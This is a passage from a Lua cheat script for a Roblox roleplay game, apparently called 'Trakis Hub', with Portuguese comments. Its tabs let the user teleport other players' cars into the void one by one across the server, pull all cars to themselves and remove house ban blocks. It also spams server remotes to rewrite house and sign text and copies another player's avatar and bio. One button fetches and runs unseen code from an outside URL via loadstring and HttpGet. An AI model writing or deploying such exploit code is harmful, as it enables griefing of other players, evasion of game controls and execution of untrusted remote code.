            if vehicle:FindFirstChild("Seats") and vehicle.Seats:FindFirstChild("VehicleSeat") then
                table.insert(cars, vehicle)
            end
        end
    end
    return cars
end

local function applyToAllCars(valueType, value)
    local cars = getAllCars()
    local carsModified = 0

    for _, car in pairs(cars) do
        local seat = car.Seats.VehicleSeat
        local target = seat:FindFirstChild(valueType)

        if target and target.Value ~= nil then
            target.Value = value
            carsModified += 1
        else
            pcall(function()
                seat[valueType] = value
                carsModified += 1
            end)
        end
    end

    newNotify("KitK4t Hub", "KitK4t Hub " .. carsModified .. " cars modified")
end

CarTab:AddTextBox({
    Title = "Car Speed",
    Placeholder = "Example: 300",
    Callback = function(text)
        local num = tonumber(text)
        if num then
            speedValue = num
            newNotify("Trakis hub", "Speed set to: " .. num)
        else
            newNotify("Trakis hub ", "Invalid number")
        end
    end
})

CarTab:AddTextBox({
    Title = "Turbo Power",
    Placeholder = "Example: 15",
    Callback = function(text)
        local num = tonumber(text)
        if num then
            turboValue = num
            newNotify("KitK4t Hub", "Turbo set to: " .. num)
        else
            newNotify("KitK4t Hub", "Invalid number")
        end
    end
})

CarTab:AddButton({
    Title = "Apply Speed",
    Callback = function()
        applyToAllCars("MaxSpeed", speedValue)
    end
})

CarTab:AddButton({
    Title = "Apply Turbo",
    Callback = function()
        applyToAllCars("Turbo", turboValue)
    end
})

local Section = CarTab:AddSection({"all car functions"})


local Players = game:GetService("Players")
local Workspace = game:GetService("Workspace")
local LocalPlayer = Players.LocalPlayer
local Camera = Workspace.CurrentCamera

-- Namespace para evitar conflitos
local TeleportCarro = {}
TeleportCarro.Players = Players
TeleportCarro.Workspace = Workspace
TeleportCarro.LocalPlayer = LocalPlayer
TeleportCarro.Camera = Camera

-- Função para exibir notificação
function TeleportCarro:MostrarNotificacao(mensagem)
    pcall(function()
        game:GetService("StarterGui"):SetCore("SendNotification", {
            Title = "Aviso",
            Text = mensagem,
            Duration = 5
        })
    end)
end

-- Função para desativar/ativar dano de queda
function TeleportCarro:ToggleFallDamage(disable)
    if not self.LocalPlayer.Character or not self.LocalPlayer.Character:FindFirstChild("Humanoid") then return false end
    local humanoid = self.LocalPlayer.Character.Humanoid
    if disable then
        humanoid:SetStateEnabled(Enum.HumanoidStateType.FallingDown, false)
        humanoid:SetStateEnabled(Enum.HumanoidStateType.Ragdoll, false)
        humanoid:SetStateEnabled(Enum.HumanoidStateType.GettingUp, true)
        humanoid.PlatformStand = false
        return true
    else
        humanoid:SetStateEnabled(Enum.HumanoidStateType.FallingDown, true)
        humanoid:SetStateEnabled(Enum.HumanoidStateType.Ragdoll, true)
        return false
    end
end

-- Função para teleportar o jogador para o assento do carro
function TeleportCarro:TeleportToSeat(seat, car)
    if not self.LocalPlayer.Character or not self.LocalPlayer.Character:FindFirstChild("Humanoid") then
        self:MostrarNotificacao("Personagem não encontrado!")
        return false
    end
    local humanoid = self.LocalPlayer.Character.Humanoid
    local rootPart = self.LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
    if not rootPart then
        self:MostrarNotificacao("Parte raiz do personagem não encontrada!")
        return false
    end

    humanoid.Sit = false
    task.wait(0.1)

    rootPart.CFrame = seat.CFrame + Vector3.new(0, 5, 0)
    task.wait(0.1)

    seat:Sit(humanoid)
    task.wait(0.5)
    return humanoid.SeatPart == seat
end

-- Função para teleportar o carro para o void com delay
function TeleportCarro:TeleportToVoid(car)
    if not car then
        self:MostrarNotificacao("Veículo inválido!")
        return
    end
    if not car.PrimaryPart then
        local body = car:FindFirstChild("Body", true) or car:FindFirstChild("Chassis", true)
        if body and body:IsA("BasePart") then
            car.PrimaryPart = body
        else
            self:MostrarNotificacao("Parte principal do veículo não encontrada!")
            return
        end
    end
    local voidPosition = Vector3.new(0, -1000, 0)
    car:SetPrimaryPartCFrame(CFrame.new(voidPosition))
    task.wait(0.5)
end

-- Função para teleportar o carro para a posição do jogador com delay
function TeleportCarro:TeleportToPlayer(car, playerPos)
    if not car then
        self:MostrarNotificacao("Veículo inválido!")
        return
    end
    if not car.PrimaryPart then
        local body = car:FindFirstChild("Body", true) or car:FindFirstChild("Chassis", true)
        if body and body:IsA("BasePart") then
            car.PrimaryPart = body
        else
            self:MostrarNotificacao("Parte principal do veículo não encontrada!")
            return
        end
    end
    local targetPos = playerPos + Vector3.new(5, 0, 5)
    car:SetPrimaryPartCFrame(CFrame.new(targetPos))
    task.wait(0.5)
end

-- Função para sair do carro e voltar à posição original
function TeleportCarro:ExitCarAndReturn(originalPos)
    if not self.LocalPlayer.Character or not self.LocalPlayer.Character:FindFirstChild("Humanoid") then return end
    local humanoid = self.LocalPlayer.Character.Humanoid
    if humanoid.SeatPart then
        humanoid.Sit = false
    end
    task.wait(0.1)
    if originalPos then
        self.LocalPlayer.Character:PivotTo(CFrame.new(originalPos))
    end
end

-- Função para atualizar a lista de carros no dropdown
function TeleportCarro:AtualizarListaCarros()
    local pastaVeiculos = self.Workspace:FindFirstChild("Vehicles")
    local listaCarros = {}
    
    if pastaVeiculos then
        for _, carro in ipairs(pastaVeiculos:GetChildren()) do
            if carro.Name:match("Car$") then
                table.insert(listaCarros, carro.Name)
            end
        end
    end
    
    return listaCarros
end


-- Toggle para matar todos os carros
CarTab:AddToggle({
    Name = "Matar todos os carros do server",
    Description = "Teleporta os carros vazios para o void sequencialmente",
    Default = false,
    Callback = function(state)
        -- Variável de controle externa para parar o loop se o toggle for desligado
        _G.KillAllCarsActive = state 

        if state then
            spawn(function()
                local player = TeleportCarro.LocalPlayer
                local character = player.Character
                if not character or not character:FindFirstChild("HumanoidRootPart") then
                    TeleportCarro:MostrarNotificacao("Personagem não encontrado!")
                    return
                end

                local originalPosition = character.HumanoidRootPart.Position
                local vehiclesFolder = TeleportCarro.Workspace:FindFirstChild("Vehicles")
                
                if not vehiclesFolder then
                    TeleportCarro:MostrarNotificacao("Pasta de veículos não encontrada!")
                    return
                end

                -- Desativa dano de queda antes de começar o processo
                TeleportCarro:ToggleFallDamage(true)

                -- Pegamos a lista de carros no momento do clique
                local cars = vehiclesFolder:GetChildren()

                for _, car in ipairs(cars) do
                    -- Verifica se o usuário desligou o toggle durante o processo
                    if not _G.KillAllCarsActive then break end

                    -- Filtra se é um carro (baseado no seu padrão de nome ou classe)
                    if car.Name:match("Car$") or car:IsA("Model") then
                        local vehicleSeat = car:FindFirstChildWhichIsA("VehicleSeat", true)
                        
                        -- Só tenta se o assento existir e estiver vazio
                        if vehicleSeat and not vehicleSeat.Occupant then
                            local success = TeleportCarro:TeleportToSeat(vehicleSeat, car)
                            
                            if success then
                                task.wait(0.1) -- Pequeno delay para garantir que o server reconheceu que você sentou
                                TeleportCarro:TeleportToVoid(car)
                                TeleportCarro:ExitCarAndReturn(originalPosition)
                                task.wait(0.5) -- Delay entre um carro e outro para evitar crash/kick
                            end
                        end
                    end
                end

-- Finaliza o processo
                TeleportCarro:ToggleFallDamage(false)
                TeleportCarro:MostrarNotificacao("Limpeza de carros finalizada!")
            end)
        else
            _G.KillAllCarsActive = false
            TeleportCarro:ToggleFallDamage(false)
        end
    end
})



local Section = CarTab:AddSection({"functions dos carro"})

-- Criar o dropdown
local Dropdown = CarTab:AddDropdown({
    Name = "Selecionar Carro do Jogador",
    Description = "Selecione o carro de um jogador",
    Default = nil,
    Options = TeleportCarro:AtualizarListaCarros(),
    Callback = function(carroSelecionado)
        _G.SelectedVehicle = carroSelecionado
    end
})

-- Toggle para ver a câmera do carro selecionado
CarTab:AddToggle({
    Name = "Ver Câmera do Carro Selecionado",
    Description = "Foca a câmera no carro selecionado",
    Default = false,
    Callback = function(state)
        if state then
            if not _G.SelectedVehicle or _G.SelectedVehicle == "" then
                TeleportCarro:MostrarNotificacao("Nenhum carro selecionado!")
                return
            end

            local vehiclesFolder = TeleportCarro.Workspace:FindFirstChild("Vehicles")
            if not vehiclesFolder then
                TeleportCarro:MostrarNotificacao("Pasta de veículos não encontrada!")
                return
            end

            local vehicle = vehiclesFolder:FindFirstChild(_G.SelectedVehicle)
            if not vehicle then
                TeleportCarro:MostrarNotificacao("Carro selecionado não encontrado!")
                return
            end

            local vehicleSeat = vehicle:FindFirstChildWhichIsA("VehicleSeat", true)
            if not vehicleSeat then
                TeleportCarro:MostrarNotificacao("Assento do carro não encontrado!")
                return
            end

            -- Salvar o estado original da câmera
            TeleportCarro.OriginalCameraSubject = TeleportCarro.Camera.CameraSubject
            TeleportCarro.OriginalCameraType = TeleportCarro.Camera.CameraType

            -- Ajustar a câmera para o assento do carro, mesmo se ocupado
            TeleportCarro.Camera.CameraSubject = vehicleSeat
            TeleportCarro.Camera.CameraType = Enum.CameraType.Follow
            TeleportCarro:MostrarNotificacao("Câmera ajustada para o carro " .. _G.SelectedVehicle .. "!")
        else
            -- Restaurar a câmera ao estado original
            if TeleportCarro.OriginalCameraSubject then
                TeleportCarro.Camera.CameraSubject = TeleportCarro.OriginalCameraSubject
                TeleportCarro.Camera.CameraType = TeleportCarro.OriginalCameraType or Enum.CameraType.Custom
                TeleportCarro:MostrarNotificacao("Câmera restaurada ao normal!")
                TeleportCarro.OriginalCameraSubject = nil
                TeleportCarro.OriginalCameraType = nil
            end
        end
    end
})

-- Atualizar o dropdown dinamicamente
TeleportCarro.Workspace:WaitForChild("Vehicles").ChildAdded:Connect(function()
    Dropdown:Set(TeleportCarro:AtualizarListaCarros())
end)
TeleportCarro.Workspace:WaitForChild("Vehicles").ChildRemoved:Connect(function()
    Dropdown:Set(TeleportCarro:AtualizarListaCarros())
end)

local Section = CarTab:AddSection({"functions kill e trazer"})

-- Botão para destruir carro selecionado
CarTab:AddButton({
    Name = "Destruir Carro Selecionado",
    Description = "Teleporta o carro selecionado para o void",
    Callback = function()
        if not _G.SelectedVehicle or _G.SelectedVehicle == "" then
            TeleportCarro:MostrarNotificacao("Nenhum carro selecionado!")
            return
        end

        local vehiclesFolder = TeleportCarro.Workspace:FindFirstChild("Vehicles")
        if not vehiclesFolder then
            TeleportCarro:MostrarNotificacao("Pasta de veículos não encontrada!")
            return
        end

        local vehicle = vehiclesFolder:FindFirstChild(_G.SelectedVehicle)
        if not vehicle then
            TeleportCarro:MostrarNotificacao("Carro selecionado não encontrado!")
            return
        end

        local vehicleSeat = vehicle:FindFirstChildWhichIsA("VehicleSeat", true)
        if not vehicleSeat then
            TeleportCarro:MostrarNotificacao("Assento do carro não encontrado!")
            return
        end

        if vehicleSeat.Occupant then
            TeleportCarro:MostrarNotificacao("O kill car não foi possível, há alguém sentado no assento do motorista!")
            return
        end

        local originalPos
        if TeleportCarro.LocalPlayer.Character and TeleportCarro.LocalPlayer.Character:FindFirstChild("HumanoidRootPart") then
            originalPos = TeleportCarro.LocalPlayer.Character.HumanoidRootPart.Position
        else
            TeleportCarro:MostrarNotificacao("Personagem do jogador não encontrado!")
            return
        end

        local isFallDamageOff = TeleportCarro:ToggleFallDamage(true)
        local success = TeleportCarro:TeleportToSeat(vehicleSeat, vehicle)
        if success then
            TeleportCarro:TeleportToVoid(vehicle)
            TeleportCarro:MostrarNotificacao("Carro " .. _G.SelectedVehicle .. " foi teleportado para o void!")
            TeleportCarro:ExitCarAndReturn(originalPos)
        else
            TeleportCarro:MostrarNotificacao("Falha ao sentar no carro!")
        end
        TeleportCarro:ToggleFallDamage(false)
    end
})

-- Botão para trazer carro selecionado
CarTab:AddButton({
    Name = "Trazer Carro Selecionado",
    Description = "Teleporta o carro selecionado para sua posição",
    Callback = function()
        if not _G.SelectedVehicle or _G.SelectedVehicle == "" then
            TeleportCarro:MostrarNotificacao("Nenhum carro selecionado!")
            return
        end

        local vehiclesFolder = TeleportCarro.Workspace:FindFirstChild("Vehicles")
        if not vehiclesFolder then
            TeleportCarro:MostrarNotificacao("Pasta de veículos não encontrada!")
            return
        end

        local vehicle = vehiclesFolder:FindFirstChild(_G.SelectedVehicle)
        if not vehicle then
            TeleportCarro:MostrarNotificacao("Carro selecionado não encontrado!")
            return
        end

        local vehicleSeat = vehicle:FindFirstChildWhichIsA("VehicleSeat", true)
        if not vehicleSeat then
            TeleportCarro:MostrarNotificacao("Assento do carro não encontrado!")
            return
        end

        if vehicleSeat.Occupant then
            TeleportCarro:MostrarNotificacao("O teleporte do carro não foi possível, há alguém sentado no assento do motorista!")
            return
        end

        local originalPos
        if TeleportCarro.LocalPlayer.Character and TeleportCarro.LocalPlayer.Character:FindFirstChild("HumanoidRootPart") then
            originalPos = TeleportCarro.LocalPlayer.Character.HumanoidRootPart.Position
        else
            TeleportCarro:MostrarNotificacao("Personagem do jogador não encontrado!")
            return
        end

        local isFallDamageOff = TeleportCarro:ToggleFallDamage(true)
        local success = TeleportCarro:TeleportToSeat(vehicleSeat, vehicle)
        if success then
            TeleportCarro:TeleportToPlayer(vehicle, originalPos)
            TeleportCarro:MostrarNotificacao("Carro " .. _G.SelectedVehicle .. " foi teleportado para você!")
            TeleportCarro:ExitCarAndReturn(originalPos)
        else
            TeleportCarro:MostrarNotificacao("Falha ao sentar no carro!")
        end
        TeleportCarro:ToggleFallDamage(false)
    end
})

-- Botão para trazer todos os carros
CarTab:AddButton({
    Name = "Trazer Todos os Carros",
    Description = "Teleporta todos os carros do servidor para sua posição",
    Callback = function()
        local originalPos
        if TeleportCarro.LocalPlayer.Character and TeleportCarro.LocalPlayer.Character:FindFirstChild("HumanoidRootPart") then
            originalPos = TeleportCarro.LocalPlayer.Character.HumanoidRootPart.Position
        else
            TeleportCarro:MostrarNotificacao("Personagem do jogador não encontrado!")
            return
        end

        local vehiclesFolder = TeleportCarro.Workspace:FindFirstChild("Vehicles")
        if not vehiclesFolder then
            TeleportCarro:MostrarNotificacao("Pasta de veículos não encontrada!")
            return
        end

        local isFallDamageOff = TeleportCarro:ToggleFallDamage(true)
        local cars = {}
        for _, car in ipairs(vehiclesFolder:GetChildren()) do
            if car.Name:match("Car$") then
                table.insert(cars, car)
            end
        end

        for _, car in ipairs(cars) do
            local vehicleSeat = car:FindFirstChildWhichIsA("VehicleSeat", true)
            if vehicleSeat and vehicleSeat.Occupant == nil then
                local success = TeleportCarro:TeleportToSeat(vehicleSeat, car)
                if success then
                    TeleportCarro:TeleportToPlayer(car, originalPos)
                    TeleportCarro:ExitCarAndReturn(originalPos)
                    TeleportCarro:MostrarNotificacao("Carro " .. car.Name .. " foi teleportado para você!")
                    task.wait(1)
                else
                    TeleportCarro:MostrarNotificacao("Falha ao sentar no carro " .. car.Name .. "!")
                end
            else
                if vehicleSeat then
                    TeleportCarro:MostrarNotificacao("Carro " .. car.Name .. " ignorado: alguém está no assento do motorista!")
                else
                    TeleportCarro:MostrarNotificacao("Carro " .. car.Name .. " ignorado: assento não encontrado!")
                end
            end
        end

        TeleportCarro:ToggleFallDamage(false)
        if #cars == 0 then
            TeleportCarro:MostrarNotificacao("Nenhum carro disponível para teleportar!")
        end
    end
})

-- Manter o estado de dano de queda ao recarregar o personagem
local fallDamageDisabled = false
TeleportCarro.LocalPlayer.CharacterAdded:Connect(function(character)
    local humanoid = character:WaitForChild("Humanoid")
    if fallDamageDisabled then
        humanoid:SetStateEnabled(Enum.HumanoidStateType.FallingDown, false)
        humanoid:SetStateEnabled(Enum.HumanoidStateType.Ragdoll, false)
        humanoid:SetStateEnabled(Enum.HumanoidStateType.GettingUp, true)
        humanoid.PlatformStand = false
    else
        humanoid:SetStateEnabled(Enum.HumanoidStateType.FallingDown, true)
        humanoid:SetStateEnabled(Enum.HumanoidStateType.Ragdoll, true)
    end
end)

CarTab:AddSection({"Vehicle - Rgb"})
local function vehiclergb()
    local Players = game:GetService("Players")
    local RunService = game:GetService("RunService")

    local player = Players.LocalPlayer
    local remote = player:WaitForChild("PlayerGui")
        :WaitForChild("MainGUIHandler")
        :WaitForChild("VehicleControl")
        :WaitForChild("UIColorPicker")
        :WaitForChild("SetColor")

    return RunService.RenderStepped:Connect(function()
        local color = Color3.fromRGB(
            math.random(0, 255),
            math.random(0, 255),
            math.random(0, 255)
        )
        remote:FireServer(color)
    end)
end

local vehicleRgbConnection

CarTab:AddToggle({
    Name = "Vehicle - Rgb",
    Default = false,
    Callback = function(value)
        if value then
            if not vehicleRgbConnection then
                vehicleRgbConnection = vehiclergb()
            end
            print("RGB CAR ativado")
        else
            if vehicleRgbConnection then
                vehicleRgbConnection:Disconnect()
                vehicleRgbConnection = nil
            end
            print("RGB CAR desativado")
        end
    end
})


local HouseTab = Window:MakeTab({"House", "home"})
HouseTab:AddSection({"Your House"})
local RunService = game:GetService("RunService")
local rgbHouse = false
local rgbConnection

HouseTab:AddToggle({
    Name = "House - Rgb",
    Default = false,
    Callback = function(value)
        rgbHouse = value

        if rgbHouse then
            rgbConnection = RunService.RenderStepped:Connect(function()
                local color = Color3.fromHSV(
                    math.random(),
                    1,
                    1
                )

                local args = {
                    "ColorPickHouse",
                    color
                }

                game:GetService("ReplicatedStorage")
                    :WaitForChild("RE")
                    :WaitForChild("1Player1sHous1e")
                    :FireServer(unpack(args))
            end)
        else
            if rgbConnection then
                rgbConnection:Disconnect()
                rgbConnection = nil
            end
        end
    end
})
local RunService = game:GetService("RunService")
local houseTextRgb = false
local houseTextConnection

HouseTab:AddToggle({
    Name = "Housetext - Rgb",
    Default = false,
    Callback = function(value)
        houseTextRgb = value

        if houseTextRgb then
            houseTextConnection = RunService.RenderStepped:Connect(function()
                local color = Color3.fromHSV(
                    math.random(),
                    1,
                    1
                )

                local args = {
                    "PickingBusinessNameColor",
                    color
                }

                game:GetService("ReplicatedStorage")
                    :WaitForChild("RE")
                    :WaitForChild("1RPHous1eEven1tColo1r")
                    :FireServer(unpack(args))
            end)
        else
            if houseTextConnection then
                houseTextConnection:Disconnect()
                houseTextConnection = nil
            end
        end
    end
})
HouseTab:AddSection({"Hack3d Housetext"})
local RunService = game:GetService("RunService")

local hackedHouseText = false
local hackedConnection
local lastUpdate = 0
local state = false

local texts = {
    "Trakis hub",
    "Trakis Hub top",
    "Trakis Hub",
    "Trakis hub user ",
    "Hi cafezin",
    "Trakis Hub best script "
}

HouseTab:AddToggle({
    Name = "Apply Hack3d Housetext",
    Default = false,
    Callback = function(value)
        hackedHouseText = value

        if hackedHouseText then
            hackedConnection = RunService.RenderStepped:Connect(function()
                if tick() - lastUpdate < 0.35 then return end
                lastUpdate = tick()

                state = not state

                -- Alterna cor (preto / verde)
                local color = state and Color3.new(0, 0, 0) or Color3.new(0, 1, 0)

                -- Texto aleatório estilizado
                local text = texts[math.random(1, #texts)]

                -- Aplica texto
                game:GetService("ReplicatedStorage")
                    :WaitForChild("RE")
                    :WaitForChild("1RPHous1eEven1t")
                    :FireServer("BusinessName", text)

                -- Aplica cor
                game:GetService("ReplicatedStorage")
                    :WaitForChild("RE")
                    :WaitForChild("1RPHous1eEven1tColo1r")
                    :FireServer("PickingBusinessNameColor", color)
            end)
        else
if hackedConnection then
                hackedConnection:Disconnect()
                hackedConnection = nil
            end
        end
    end
})


HouseTab:AddSection({"Other Houses"})
HouseTab:AddButton({
    Name = "Remover Ban de Todas as Casas",
    Description = "Tenta remover o ban de todas as casas ",
    Callback = function()
        local successCount = 0
        local failCount = 0
        for i = 1, 37 do
            local bannedBlockName = "BannedBlock" .. i
            local bannedBlock = Workspace:FindFirstChild(bannedBlockName, true)
            if bannedBlock then
                local success, _ = pcall(function()
                    bannedBlock:Destroy()
                end)
                if success then
                    successCount = successCount + 1
                else
                    failCount = failCount + 1
                end
            end
        end
        for _, house in pairs(Workspace:GetDescendants()) do
            if house.Name:match("BannedBlock") then
                local success, _ = pcall(function()
                    house:Destroy()
                end)
                if success then
                    successCount = successCount + 1
                else
                    failCount = failCount + 1
                end
            end
        end
        if successCount > 0 then
            game.StarterGui:SetCore("SendNotification", {
                Title = "Sucesso",
                Text = "Bans removidos de " .. successCount .. " casas!",
                Duration = 5
            })
        end
        if failCount > 0 then
            game.StarterGui:SetCore("SendNotification", {
                Title = "Aviso",
                Text = "Falha ao remover bans de " .. failCount .. " casas.",
                Duration = 5
            })
        end
        if successCount == 0 and failCount == 0 then
            game.StarterGui:SetCore("SendNotification", {
                Title = "Aviso",
                Text = "Nenhum ban encontrado para remover.",
                Duration = 5
            })
        end
    end
})
HouseTab:AddSection({"Props"})
local player = game.Players.LocalPlayer

HouseTab:AddToggle({
    Name = "Disable Prop Spawn",
    Default = false,
    Callback = function(value)
        local args = { value } -- passa true ou false dependendo do toggle
        local success, err = pcall(function()
            workspace:WaitForChild("001_Lots")
                :WaitForChild(player.Name.."House")
                :WaitForChild("HousePickedByPlayer")
                :WaitForChild("HouseModel")
                :WaitForChild("Permissions:SetPropPlacementBlockedForOthers")
                :InvokeServer(unpack(args))
        end)
        if not success then
            warn("Não foi possível alterar o bloqueio de props:", err)
        end
    end
})
local player = game.Players.LocalPlayer

HouseTab:AddButton({
    Name = "Delete All Props",
    Callback = function()
        local success, err = pcall(function()
            workspace:WaitForChild("001_Lots")
                :WaitForChild(player.Name.."House")
                :WaitForChild("HousePickedByPlayer")
                :WaitForChild("HouseModel")
                :WaitForChild("Permissions:ClearProps")
                :InvokeServer()
        end)
        if not success then
            warn("Não foi possível limpar os props:", err)
        end
    end
})
HouseTab:AddSection({"Loop Scripts"})
local loopGarage = false

HouseTab:AddToggle({
    Name = "Loop Garage",
    Default = false,
    Callback = function(value)
        loopGarage = value

        if loopGarage then
            task.spawn(function()
                while loopGarage do
                    local args = {
                        "GarageDoor"
                    }

                    game:GetService("ReplicatedStorage")
                        :WaitForChild("RE")
                        :WaitForChild("1Player1sHous1e")
                        :FireServer(unpack(args))

                    task.wait(7)
                end
            end)
        end
    end
})

local FunT = Window:MakeTab({"Fun Players", "smile"})
FunT:AddSection({ "Fun Players" })


local Section = FunT:AddSection({

    Name = "Head Sit"

})



local selectedHeadSit = nil

local headSitConnection = nil



local pl = game.Players.LocalPlayer

local players = {}



local function updatePlayerList()

    players = {}

    for _, player in pairs(game.Players:GetPlayers()) do

        table.insert(players, player.Name)

    end

    return players

end



updatePlayerList()



local headSitDropdown = FunT:AddDropdown({

    Name = "Select a Player",

    Default = "",

    Options = players,

    Callback = function(Value)

        selectedHeadSit = Value

    end

})



FunT:AddToggle({

    Name = "Head Sit",

    Default = false,

    Callback = function(bool)

        local player = game.Players.LocalPlayer

        local character = player.Character or player.CharacterAdded:Wait()

        local humanoidRootPart = character:WaitForChild("HumanoidRootPart")

        local humanoid = character:WaitForChild("Humanoid")



        if not selectedHeadSit or selectedHeadSit == "" then

            return false

        end



        local selectedPlayer = game.Players:FindFirstChild(selectedHeadSit)



        if bool then

            if selectedPlayer and selectedPlayer.Character then

                humanoid.Sit = true



                if headSitConnection then

                    headSitConnection:Disconnect()

                end



                headSitConnection = game:GetService("RunService").Heartbeat:Connect(function()

                    if selectedPlayer.Character and selectedPlayer.Character:FindFirstChild("Head") and humanoid.Sit then

                        local targetHead = selectedPlayer.Character.Head

                        humanoidRootPart.CFrame = targetHead.CFrame * CFrame.Angles(0, 0, 0) * CFrame.new(0, 1.6, 0.4)

                    else

                        if headSitConnection then

                            headSitConnection:Disconnect()

                            headSitConnection = nil

                            humanoid.Sit = false

                        end

                    end

                end)

            else

                return false

            end

        else

            if headSitConnection then

                headSitConnection:Disconnect()

                headSitConnection = nil

            end

            humanoid.Sit = false

        end

    end

})



FunT:AddButton({

    Name = "Update Player List",

    Callback = function()

        local updatedPlayers = updatePlayerList()

        if headSitDropdown and updatedPlayers then

            pcall(function()

                headSitDropdown:Refresh(updatedPlayers)

            end)

            if selectedHeadSit and not game.Players:FindFirstChild(selectedHeadSit) then

                selectedHeadSit = nil

                pcall(function()

                    headSitDropdown:Set("")

                end)

            end

        end

    end

})

local Section2 = FunT:AddSection({

    Name = "Placa"

})

local texto = ""

local function trocaplaca(all, txt)
if all then
for _,v in next, game:GetService("Players"):GetPlayers() do
if v.Character and v.Character:FindFirstChild("Sign") then
v.Character:FindFirstChild("Sign").ToolSound:FireServer("Sign", "SignWords", txt)
end
end
else
if selectedHeadSit.Character and selectedHeadSit.Character:FindFirstChild("Sign") then
selectedHeadSit.Character:FindFirstChild("Sign").ToolSound:FireServer("Sign", "SignWords", txt)
end
end
end

FunT:AddTextBox({
    Name = "Texto",
    PlaceholderText = "Texto da placa",
    Callback = function(value)
        texto = value
    end
})

FunT:AddButton({
    Name = "Placa troca all",
    Callback = function(value)
        trocaplaca(true, texto)
    end
})

local Section = FunT:AddSection({"Browser"})

FunT:AddButton({
    Name = "Browser by Trakis hub - It doesn't work on Delta.",
    Callback = function()
        loadstring(game:HttpGet("https://api.rubis.app/v2/scrap/09WI0rdvCDdDuIHd/raw"))()
    end
})


local Tab = Window:MakeTab({"Avatar", "shirt"})



Tab:AddSection({ Name = "Avatar" })



Tab:AddSection({ Name = "Copy Avatar" })

local Players = game:GetService("Players")

local ReplicatedStorage = game:GetService("ReplicatedStorage")

local Remotes = ReplicatedStorage:WaitForChild("Remotes")



local Target = nil



local function GetPlayerNames()

    local PlayerNames = {}

    for _, player in ipairs(Players:GetPlayers()) do

        table.insert(PlayerNames, player.Name)

    end

    return PlayerNames

end



local Dropdown = Tab:AddDropdown({

    Name = "Select Player",

    Options = GetPlayerNames(),

    Default = Target,

    Callback = function(Value)

        Target = Value

    end

})



local function UpdateDropdown()

    Dropdown:Refresh(GetPlayerNames(), true)

end



Players.PlayerAdded:Connect(UpdateDropdown)

Players.PlayerRemoving:Connect(UpdateDropdown)

Tab:AddButton({

    Name = "Copy Avatar",

    Callback = function()

        if not Target then return end



local LP = Players.LocalPlayer

        local LChar = LP.Character

        local TPlayer = Players:FindFirstChild(Target)



        if TPlayer and TPlayer.Character then

            local LHumanoid = LChar and LChar:FindFirstChildOfClass("Humanoid")

            local THumanoid = TPlayer.Character:FindFirstChildOfClass("Humanoid")



            if LHumanoid and THumanoid then

                local LDesc = LHumanoid:GetAppliedDescription()



                for _, acc in ipairs(LDesc:GetAccessories(true)) do

                    if acc.AssetId and tonumber(acc.AssetId) then

                        Remotes.Wear:InvokeServer(tonumber(acc.AssetId))

                        task.wait(0.2)

                    end

                end



                if tonumber(LDesc.Shirt) then

                    Remotes.Wear:InvokeServer(tonumber(LDesc.Shirt))

                    task.wait(0.2)

                end



                if tonumber(LDesc.Pants) then

                    Remotes.Wear:InvokeServer(tonumber(LDesc.Pants))

                    task.wait(0.2)

                end



                if tonumber(LDesc.Face) then

                    Remotes.Wear:InvokeServer(tonumber(LDesc.Face))

                    task.wait(0.2)

                end



                local PDesc = THumanoid:GetAppliedDescription()



                local argsBody = {

                    [1] = {

                        [1] = PDesc.Torso,

                        [2] = PDesc.RightArm,

                        [3] = PDesc.LeftArm,

                        [4] = PDesc.RightLeg,

                        [5] = PDesc.LeftLeg,

                        [6] = PDesc.Head

                    }

                }

                Remotes.ChangeCharacterBody:InvokeServer(unpack(argsBody))

                task.wait(0.5)



                if tonumber(PDesc.Shirt) then

                    Remotes.Wear:InvokeServer(tonumber(PDesc.Shirt))

                    task.wait(0.3)

                end



                if tonumber(PDesc.Pants) then

                    Remotes.Wear:InvokeServer(tonumber(PDesc.Pants))

                    task.wait(0.3)

                end



                if tonumber(PDesc.Face) then

                    Remotes.Wear:InvokeServer(tonumber(PDesc.Face))

                    task.wait(0.3)

                end



                for _, v in ipairs(PDesc:GetAccessories(true)) do

                    if v.AssetId and tonumber(v.AssetId) then

                        Remotes.Wear:InvokeServer(tonumber(v.AssetId))

                        task.wait(0.3)

                    end

                end



                local SkinColor = TPlayer.Character:FindFirstChild("Body Colors")

                if SkinColor then

                    Remotes.ChangeBodyColor:FireServer(tostring(SkinColor.HeadColor))

                    task.wait(0.3)

                end



                if tonumber(PDesc.IdleAnimation) then

                    Remotes.Wear:InvokeServer(tonumber(PDesc.IdleAnimation))

                    task.wait(0.3)

                end



                local Bag = TPlayer:FindFirstChild("PlayersBag")

                if Bag then

                    if Bag:FindFirstChild("RPName") and Bag.RPName.Value ~= "" then

                        Remotes.RPNameText:FireServer("RolePlayName", Bag.RPName.Value)

                        task.wait(0.3)

                    end

                    if Bag:FindFirstChild("RPBio") and Bag.RPBio.Value ~= "" then

                        Remotes.RPNameText:FireServer("RolePlayBio", Bag.RPBio.Value)

                        task.wait(0.3)

                    end

                    if Bag:FindFirstChild("RPNameColor") then

                        Remotes.RPNameColor:FireServer("PickingRPNameColor", Bag.RPNameColor.Value)

                        task.wait(0.3)

                    end

                    if Bag:FindFirstChild("RPBioColor") then

                        Remotes.RPNameColor:FireServer("PickingRPBioColor", Bag.RPBioColor.Value)

                        task.wait(0.3)

                    end

                end

            end

        end

    end

})

Tab:AddSection({ "Character" })

local colors = { "Bright red", "Lime green", "Bright blue", "Bright yellow", "Bright cyan", "Hot pink", "Royal purple" }

local rgbEnabled = false



local function changeColor(color)

    local args = { color }

    game:GetService("ReplicatedStorage"):WaitForChild("Remotes"):WaitForChild("ChangeBodyColor"):FireServer(unpack(args))

end



local function toggleRGBCharacter(enabled)

    rgbEnabled = enabled

    if rgbEnabled then

        while rgbEnabled do

            for _, color in ipairs(colors) do

                if not rgbEnabled then return end

                changeColor(color)

                wait(0.5)

            end

        end

    end

end

Tab:AddToggle({

    Name = "RGB Character",

    Description = "Make your character RGB",

    Default = false,

    Callback = function(value)

        toggleRGBCharacter(value)

    end

})


-- ============================================================
--  ABA PROPS  (porte do Spectra Hub -> estilo Solyx Hub)
--  Cole depois de criar o `Window`.
--  Só mexe nos SEUS props (nome do prop contém o seu nome).
-- ============================================================
do
    local Players = game:GetService("Players")
    local ReplicatedStorage = game:GetService("ReplicatedStorage")
    local RunService = game:GetService("RunService")

    local LocalPlayer = Players.LocalPlayer
    local RE = ReplicatedStorage:WaitForChild("RE")

    -- Prop que o Spawn Prop usa (troque aqui se quiser outro)
    local SPAWN_PROP = { "FurnitureBleachers", "Furniture" }
